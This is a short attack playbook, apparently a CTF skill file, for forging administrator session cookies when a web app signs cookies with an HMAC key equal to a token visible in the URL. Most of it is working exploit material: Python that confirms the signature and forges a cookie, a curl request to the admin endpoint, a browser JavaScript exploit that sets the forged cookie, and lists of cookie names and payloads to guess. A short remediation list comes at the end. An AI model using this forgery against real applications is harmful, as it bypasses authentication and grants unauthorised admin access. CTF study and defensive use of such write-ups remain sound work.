# Cookie HMAC key reuse → admin authentication bypass

> When the server reuses a publicly visible URL access token as the Cookie signing key, and the admin panel trusts claim fields inside the Cookie payload directly, an attacker can forge an administrator identity.

---

## When this applies

- The target is a web application whose URL path carries an `access_token` / `token` / `key` parameter
- Responses set a signed Cookie (e.g. `student_gate=<payload>.<signature>`)
- Several signed Cookies (student side + admin side) may share one key
- The admin Cookie payload carries a client-controlled privilege claim (e.g. `{"admin":true}`)

## Keywords

- HMAC key reuse
- Known-key session forgery
- Client-side claims-based auth
- Cookie signature bypass

## Attack flow

### Step 1: extract the access token from the URL

The entry URL usually exposes it:

```
/access/blD4QO5On1O7G3M47ZxE4u93Qw4dr1ra
```

Extract the token:

```
blD4QO5On1O7G3M47ZxE4u93Qw4dr1ra
```

### Step 2: observe the student_gate Cookie

Hitting the entry sets a signed Cookie in the response headers. The format is usually:

```
Set-Cookie: <name>=<base64url(payload)>.<base64url(signature)>
```

Decode the payload to confirm its structure.

### Step 3: verify the signing algorithm

Use the known access token as the HMAC key and try to reproduce the signature:

```python
import hmac, hashlib, base64

access_token = "token extracted from the URL"
payload_b64 = "payload part extracted from the Cookie"
expected_sig = "signature part extracted from the Cookie"

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode().rstrip("=")

computed = b64url(hmac.new(
    access_token.encode(),
    payload_b64.encode(),
    hashlib.sha256
).digest())

print("match" if computed == expected_sig else "no match")
```

A match confirms that `the access token is the HMAC key`.

### Step 4: guess the admin Cookie name and payload shape

Common admin Cookie names:

- `admin_session`
- `admin_token`
- `admin_auth`
- `manage_token`
- `backstage_session`

Payload shapes to probe (try them one by one until a 200 comes back):

```json
{"admin":true}
{"role":"admin"}
{"isAdmin":true}
{"access":"admin"}
{"level":"admin"}
{"user":"admin"}
{"authenticated":true}
{"type":"admin"}
```

### Step 5: forge the admin Cookie

```python
import hmac, hashlib, json, base64

access_token = "the known token"
payload = {"admin": True}

def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode().rstrip("=")

payload_b64 = b64url(json.dumps(payload, separators=(",", ":")).encode())
sig = b64url(hmac.new(
    access_token.encode(), payload_b64.encode(), hashlib.sha256
).digest())

cookie = f"admin_session={payload_b64}.{sig}"
print(cookie)
```

### Step 6: verify admin privileges

```bash
curl -k -H "Cookie: <cookie from the previous step>" https://target/api/admin/me
```

A response of `{"admin":true}`, or 200 with admin data, means success.

## Browser reproduction

```javascript
async function exploit() {
  const token = location.pathname.split('/access/')[1];
  const enc = new TextEncoder();
  const key = await crypto.subtle.importKey('raw', enc.encode(token),
    { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']);
  const payload = btoa('{"admin":true}').replace(/=/g, '');
  const sig = await crypto.subtle.sign('HMAC', key, enc.encode(payload));
  const sigB64 = btoa(String.fromCharCode(...new Uint8Array(sig)))
    .replace(/=/g, '').replace(/\+/g, '-').replace(/\//g, '_');
  document.cookie = `admin_session=${payload}.${sigB64}; path=/; Secure`;
  location.reload();
}
exploit();
```

## Remediation

1. Sign Cookies with a dedicated server-side key that is never shared with URL tokens
2. Base admin privileges on a server-side session, never on client Cookie payload claims
3. Use a different signing key per role
4. Include `iat` / `exp` / `typ` claims in the Cookie and validate them
5. Handle signature parse failures quietly (return 401, never 500)

## Related cases

- class.pangbaoba.me CTF range admin bypass (student_gate and admin_session shared the access token as the HMAC key, and `{"admin":true}` granted admin directly)

## Related skills

- `CTF-Sandbox-Orchestrator/competition-web-runtime/SKILL.md` — web runtime analysis
- `CTF-Sandbox-Orchestrator/competition-jwt-claim-confusion/SKILL.md` — similar token claim confusion
- `reverse-engineering/languages-platforms.md` — JWT / OAuth references
